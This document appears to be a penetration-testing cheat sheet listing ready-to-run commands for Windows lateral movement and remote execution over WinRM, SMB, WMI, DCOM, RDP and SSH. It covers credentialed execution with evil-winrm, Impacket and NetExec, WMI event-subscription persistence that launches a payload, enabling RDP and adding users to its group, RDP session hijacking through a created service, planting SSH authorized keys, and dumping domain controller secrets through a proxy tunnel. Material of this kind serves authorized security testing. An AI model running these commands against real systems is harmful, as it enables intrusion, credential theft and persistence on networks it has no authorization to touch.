# Remote Management & Execution

Use the least invasive remote-management path that proves access.

---

## 1. WinRM (Ports `5985` / `5986`)

```bash
# Check availability & validate credentials
nmap -p 5985,5986 <TARGET_IP>
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc winrm <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'

# evil-winrm (password, SSL, Kerberos, upload/download, PS script directory)
evil-winrm -i <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
evil-winrm -i <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -S
KRB5CCNAME='<CCACHE_FILE>' evil-winrm -i <TARGET_HOST> -u '<USERNAME>' -r '<DOMAIN>'
evil-winrm -i <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -s /opt/PowerSploit/
# Inside evil-winrm:
# upload <LOCAL_FILE> C:\Windows\Temp\<REMOTE_FILE>
# download C:\Windows\Temp\<REMOTE_FILE> <LOCAL_FILE>
```

```cmd
winrs -r:<TARGET_IP> -u:<DOMAIN>\<USERNAME> -p:<PASSWORD> "whoami"
```

```powershell
# PowerShell Remoting (Invoke-Command / New-PSSession)
$cred = New-Object System.Management.Automation.PSCredential('<DOMAIN>\<USERNAME>', (ConvertTo-SecureString '<PASSWORD>' -AsPlainText -Force))
Invoke-Command -ComputerName <TARGET_IP> -Credential $cred -ScriptBlock { whoami; hostname }
Invoke-Command -ComputerName <TARGET_IP> -Credential $cred -FilePath 'C:\local\script.ps1'

$session = New-PSSession -ComputerName <TARGET_IP> -Credential $cred
Enter-PSSession -Session $session
Copy-Item -Path 'C:\local\file.exe' -Destination 'C:\Windows\Temp\file.exe' -ToSession $session
```

---

## 2. SMB Execution (Port `445`)

```bash
# List shares & find unsigned SMB targets
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --shares
nxc smb <SUBNET>/24 --gen-relay-list unsigned_targets.txt

# NetExec SMB execution & file upload
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -x 'whoami'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' -X 'Get-Process'
nxc smb <SUBNET>/24 -u '<USERNAME>' -p '<PASSWORD>' --exec-method smbexec -x 'whoami'
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --put-file <LOCAL_FILE> '\Windows\Temp\<REMOTE_FILE>'

# Impacket SMB tools (PsExec = noisy service binary; SMBExec = no binary; ATExec = scheduled task)
impacket-smbclient '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
impacket-psexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
impacket-smbexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
impacket-atexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' 'whoami'
```

```cmd
:: Windows Sysinternals PsExec
PsExec.exe \\<TARGET_IP> -u <DOMAIN>\<USERNAME> -p <PASSWORD> cmd
PsExec.exe \\<TARGET_IP> -u <DOMAIN>\<USERNAME> -p <PASSWORD> -s cmd
```

---

## 3. WMI & CIM (Port `135` + Dynamic)

`wmiexec` executes via `Win32_Process.Create()` without creating a service. For the full WMI reference (Event Subscriptions, `mofcomp`, `SharpWMI`, `Win32_ShadowCopy` `NTDS.dit`, `COR_PROFILER`, and Sysmon/Splunk hunting), see [WMI Attacks](../windows-privesc/wmi-attacks.md).

```bash
impacket-wmiexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
impacket-wmiexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' 'cmd /c whoami'
KRB5CCNAME='<CCACHE_FILE>' impacket-wmiexec -k -no-pass '<DOMAIN>/<USERNAME>@<TARGET_HOST>'
```

```cmd
wmic /node:<TARGET_IP> /user:"<DOMAIN>\<USERNAME>" /password:"<PASSWORD>" process call create "cmd.exe /c whoami"
```

```powershell
# PowerShell WMI / CIM
Invoke-WmiMethod -Class Win32_Process -Name Create -ArgumentList 'cmd.exe /c whoami' -ComputerName <TARGET_IP> -Credential $cred
$session = New-CimSession -ComputerName <TARGET_IP> -Credential $cred
Invoke-CimMethod -CimSession $session -ClassName Win32_Process -MethodName Create -Arguments @{CommandLine='cmd.exe /c whoami'}
Get-CimInstance -CimSession $session -ClassName Win32_Process | Select-Object Name, ProcessId

# Remote WMI Event Subscription (triggers on matching WQL event; clean up filter/consumer/binding after test)
$Filter = Set-WmiInstance -Namespace root\subscription -Class __EventFilter -Arguments @{
    Name = '<FILTER_NAME>'; QueryLanguage = 'WQL'
    Query = "SELECT * FROM __InstanceModificationEvent WITHIN 60 WHERE TargetInstance ISA 'Win32_PerfFormattedData_PerfOS_System'"
} -ComputerName <TARGET_IP> -Credential $cred
$Consumer = Set-WmiInstance -Namespace root\subscription -Class CommandLineEventConsumer -Arguments @{
    Name = '<CONSUMER_NAME>'; CommandLineTemplate = 'C:\Windows\Temp\<PAYLOAD>.exe'
} -ComputerName <TARGET_IP> -Credential $cred
```

---

## 4. DCOM (Port `135` + Dynamic)

```bash
# Impacket dcomexec & NetExec mmcexec
impacket-dcomexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>'
impacket-dcomexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<TARGET_IP>' -object MMC20   # or ShellWindows / ShellBrowserWindow
nxc smb <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>' --exec-method mmcexec -x 'whoami'
```

```powershell
# MMC20.Application
$com = [Activator]::CreateInstance([Type]::GetTypeFromProgID('MMC20.Application', '<TARGET_IP>'))
$com.Document.ActiveView.ExecuteShellCommand('cmd.exe', $null, '/c <COMMAND>', 'Minimized')

# ShellBrowserWindow (CLSID C08AFD90-F2A1-11D1-8455-00A0C91F3880)
$com = [Activator]::CreateInstance([Type]::GetTypeFromCLSID('C08AFD90-F2A1-11D1-8455-00A0C91F3880', '<TARGET_IP>'))
$com.Document.Application.ShellExecute('cmd.exe', '/c <COMMAND>', 'C:\Windows\System32', $null, 0)

# ShellWindows (CLSID 9BA05972-F6A8-11CF-A442-00A0C90A8F39)
$com = [Activator]::CreateInstance([Type]::GetTypeFromCLSID('9BA05972-F6A8-11CF-A442-00A0C90A8F39', '<TARGET_IP>'))
$item = $com.Item()
$item.Document.Application.ShellExecute('cmd.exe', '/c <COMMAND>', 'C:\Windows\System32', $null, 0)
```

---

## 5. RDP (Port `3389`)

```bash
nmap -p 3389 --script rdp-enum-encryption <TARGET_IP>
nxc rdp <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
xfreerdp /u:'<DOMAIN>\<USERNAME>' /p:'<PASSWORD>' /v:<TARGET_IP> /cert:ignore
rdesktop -u '<USERNAME>' -p '<PASSWORD>' <TARGET_IP>
```

```powershell
# Check RDP via WMI
Get-WmiObject -Class Win32_TerminalServiceSetting -Namespace root\cimv2\TerminalServices | Select-Object AllowTSConnections
```

```cmd
mstsc /v:<TARGET_IP>

:: Check & enable RDP + Restricted Admin Mode (requires Admin; clean up after engagement)
reg query "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections
reg add "HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Terminal Server" /v fDenyTSConnections /t REG_DWORD /d 0 /f
netsh advfirewall firewall set rule group="remote desktop" new enable=Yes
net localgroup "Remote Desktop Users" <USERNAME> /add
reg add HKLM\System\CurrentControlSet\Control\Lsa /t REG_DWORD /v DisableRestrictedAdmin /d 0x0 /f

:: RDP Session Hijacking (SYSTEM only)
query session /server:<TARGET_IP>
tscon <SESSION_ID> /dest:<OUR_SESSION_NAME>
sc create hijack binPath= "cmd /k tscon <SESSION_ID> /dest:rdp-tcp#<OUR_ID>"
sc start hijack
```

---

## 6. SSH (Port `22`)

```bash
nmap -p 22 <TARGET_IP>
nxc ssh <TARGET_IP> -u '<USERNAME>' -p '<PASSWORD>'
ssh '<DOMAIN>\<USERNAME>@<TARGET_IP>'
ssh -i <PRIVATE_KEY> '<USERNAME>@<TARGET_IP>'
ssh '<USERNAME>@<TARGET_IP>' 'whoami && hostname'
```

```powershell
# Key paths on Windows OpenSSH (inspect or add authorized key):
# C:\Users\<USERNAME>\.ssh\authorized_keys
# C:\ProgramData\ssh\administrators_authorized_keys

# Enable OpenSSH Server on Windows (requires Admin)
Add-WindowsCapability -Online -Name OpenSSH.Server~~~~0.0.1.0
Start-Service sshd; Set-Service -Name sshd -StartupType Automatic
New-NetFirewallRule -Name sshd -DisplayName 'OpenSSH Server' -Enabled True -Direction Inbound -Protocol TCP -Action Allow -LocalPort 22
```

---

## 7. Multi-Hop Lateral Movement & Notes

```bash
# Route Impacket tools through an active SOCKS5 tunnel (e.g., Chisel / Ligolo-ng / SSH)
proxychains4 impacket-wmiexec '<DOMAIN>/<USERNAME>:<PASSWORD>@<INTERNAL_IP>'
proxychains4 impacket-secretsdump '<DOMAIN>/<USERNAME>:<PASSWORD>@<DC_IP>'
```

* Confirm administrative access before attempting execution.
* Prefer a single command over an interactive shell when it answers the question.
* Record the command and output for evidence, and remove uploaded files or configuration changes during cleanup.
